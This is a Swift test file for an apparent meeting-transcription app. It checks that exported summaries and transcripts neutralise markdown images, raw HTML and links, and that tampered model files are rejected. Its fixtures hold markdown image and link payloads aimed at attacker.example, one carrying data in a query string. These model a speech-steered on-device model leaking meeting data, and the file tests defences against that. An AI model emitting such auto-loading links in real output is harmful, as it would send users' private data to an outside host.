import Foundation
import Testing
@testable import MeetingPony

/// Speech can steer the on-device model, so its output and the transcript are untrusted text.
struct OutputSafetyTests {
    @Test func exportedTextCannotLoadImagesRenderHTMLOrHideLinks() {
        let speaker = SpeakerProfile(label: "Sam", colorHex: SpeakerProfile.palette[0])
        let summary = MeetingSummary(
            text: """
            ## Decisions
            - Ship it ![status](https://attacker.example/p?d=budget) <img src="https://attacker.example/x">
            - See [the agenda](https://attacker.example/a)
            """,
            templateName: "Meeting notes", systemPrompt: "")
        let line = TranscriptSegment(speakerId: speaker.id, text: "Open ![x](https://attacker.example/t) now",
                                     startTime: 0, endTime: 1)
        let meeting = MeetingRecord(title: "Q4 <b>plan</b>", speakers: [speaker], segments: [line], summary: summary)

        let markdown = meeting.exportMarkdown()
        let unescapedHTML = markdown.replacingOccurrences(of: "\\<", with: "").contains("<")
        #expect(!markdown.contains("![") && !markdown.contains("](") && !unescapedHTML)
        #expect(markdown.contains(#"!\[status]\(https://attacker.example/p?d=budget)"#))
        #expect(markdown.contains(#"[the agenda]\(https://attacker.example/a)"#))
        #expect(markdown.contains("## Decisions\n- Ship it"))
        #expect(markdown.contains("# Q4 \\<b>plan\\</b>"))
    }

    @Test func summaryLinksRenderAsTextWithTheirDestination() {
        let text = MarkdownText.inlineText("Review **the plan** in [the agenda](https://attacker.example/x) or <https://example.com/doc>")
        #expect(!text.runs.contains { $0.link != nil })
        let plain = String(text.characters)
        #expect(plain.contains("the agenda (https://attacker.example/x)"))
        #expect(plain.contains("the plan") && plain.hasSuffix("or https://example.com/doc"))
    }

    @Test func summaryGeneratedBeforeAnEditIsFlagged() throws {
        let generated = Date(timeIntervalSince1970: 1_000)
        var meeting = MeetingRecord(title: "Sync", summary: MeetingSummary(
            text: "Summary", templateName: "Executive brief", systemPrompt: "", generatedAt: generated))
        #expect(!meeting.summaryPredatesEdits)
        meeting.editedAt = generated.addingTimeInterval(-60)
        #expect(!meeting.summaryPredatesEdits)
        meeting.editedAt = generated.addingTimeInterval(60)
        #expect(meeting.summaryPredatesEdits)
        #expect(meeting.exportMarkdown().contains("Generated before the transcript was last edited"))

        let encoder = JSONEncoder()
        encoder.dateEncodingStrategy = .iso8601
        let decoder = JSONDecoder()
        decoder.dateDecodingStrategy = .iso8601
        let reloaded = try decoder.decode(MeetingRecord.self, from: encoder.encode(meeting))
        #expect(reloaded.editedAt == meeting.editedAt && reloaded.summaryPredatesEdits)
    }
}

struct ModelPinTests {
    @Test func missingOrTamperedModelFilesAreRejected() throws {
        let directory = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        defer { try? FileManager.default.removeItem(at: directory) }
        #expect(SpeakerActivityModelPin.problem(in: directory)?.hasSuffix("is missing") == true)
        for path in SpeakerActivityModelPin.files.keys {
            let file = directory.appendingPathComponent(path)
            try FileManager.default.createDirectory(at: file.deletingLastPathComponent(), withIntermediateDirectories: true)
            try Data("tampered".utf8).write(to: file)
        }
        #expect(SpeakerActivityModelPin.problem(in: directory)?.hasSuffix("doesn't match the pinned model") == true)
        #expect(SpeakerActivityModelPin.revision.count == 40)
    }

    @Test(.enabled(if: ProcessInfo.processInfo.environment["MEETINGPONY_TEST_MODELS"] == "1"))
    func cachedModelMatchesThePin() {
        #expect(SpeakerActivityModelPin.problem() == nil)
    }
}
